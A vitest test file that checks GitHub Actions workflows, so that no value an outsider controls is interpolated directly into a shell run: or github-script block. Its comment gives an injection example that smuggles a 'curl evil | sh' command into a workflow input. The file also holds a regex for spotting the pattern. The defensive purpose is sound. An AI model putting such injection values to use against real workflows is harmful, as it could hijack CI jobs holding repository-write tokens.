import { describe, it, expect } from "vitest";
import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { parse as parseYaml } from "yaml";

/**
 * No workflow may paste a value somebody else controls into a shell script.
 *
 * `${{ inputs.x }}` inside a `run:` block is replaced with its text BEFORE the
 * shell reads the script, so a value like `x"; curl evil | sh; "` becomes
 * commands. The same holds for `github-script`'s `script:`. The safe form is to
 * hand the value over as an environment variable (`env: X: ${{ inputs.x }}`)
 * and read `"$X"`, because then the shell sees data, never code. Socket flagged
 * this in factory-review.yml, where `force` was written into a JSON string in
 * the script, on a step that holds a repository-write App token.
 *
 * What counts as somebody else's value: workflow inputs, anything in the event
 * payload (issue titles, branch names, comment bodies), and the PR head ref.
 */

const WORKFLOWS = join(__dirname, "..", "..", "templates", "workflows");
const OWN_WORKFLOWS = join(__dirname, "..", "..", ".github", "workflows");

/** A `${{ ... }}` expression that reads a value an outsider can choose. */
const UNTRUSTED = /\$\{\{[^}]*\b(inputs\.|github\.event\.|github\.head_ref)/;

/**
 * Every script a workflow file holds, as `where: text`, from its YAML (or from a
 * gh-aw markdown file's front matter, where the jobs live).
 *
 * file: the absolute path of a `.yml` or `.md` workflow file.
 */
function scripts(file: string): { where: string; text: string }[] {
  const raw = readFileSync(file, "utf8");
  const yaml = file.endsWith(".md") ? /^---\r?\n([\s\S]*?)\r?\n---/.exec(raw)?.[1] ?? "" : raw;
  const found: { where: string; text: string }[] = [];
  const walk = (node: unknown, path: string): void => {
    if (Array.isArray(node)) node.forEach((n, i) => walk(n, `${path}[${i}]`));
    else if (node !== null && typeof node === "object") {
      for (const [k, v] of Object.entries(node)) {
        if (typeof v === "string" && (k === "run" || k === "script")) found.push({ where: `${path}.${k}`, text: v });
        else walk(v, `${path}.${k}`);
      }
    }
  };
  walk(parseYaml(yaml), "");
  return found;
}

function workflowFiles(dir: string): string[] {
  return readdirSync(dir)
    .filter((f) => f.endsWith(".yml") || f.endsWith(".md"))
    .map((f) => join(dir, f));
}

describe("workflows never put an outsider's value in a script", () => {
  const files = [...workflowFiles(WORKFLOWS), ...workflowFiles(OWN_WORKFLOWS)];

  it("looks at the workflows (guards against the walk finding nothing)", () => {
    expect(files).toContain(join(WORKFLOWS, "factory-run.yml"));
    expect(files).toContain(join(WORKFLOWS, "factory-setup-check.yml"));
    expect(workflowFiles(OWN_WORKFLOWS).length).toBeGreaterThan(0);
    const total = files.reduce((n, f) => n + scripts(f).length, 0);
    expect(total).toBeGreaterThan(50);
  });

  it("recognises the pattern it is meant to forbid", () => {
    expect(UNTRUSTED.test(`bsf --inputs '{"force":"\${{ inputs.force }}"}'`)).toBe(true);
    expect(UNTRUSTED.test('echo "${{ github.event.issue.title }}"')).toBe(true);
    expect(UNTRUSTED.test('echo "${{ github.head_ref }}"')).toBe(true);
    expect(UNTRUSTED.test('echo "${{ github.run_id }}"')).toBe(false);
    expect(UNTRUSTED.test('echo "$FORCE"')).toBe(false);
  });

  for (const file of files) {
    it(`${file.split(/[\\/]/).slice(-3).join("/")} passes values through env, not the script`, () => {
      const bad = scripts(file).filter((s) => UNTRUSTED.test(s.text));
      expect(bad.map((b) => b.where)).toEqual([]);
    });
  }
});
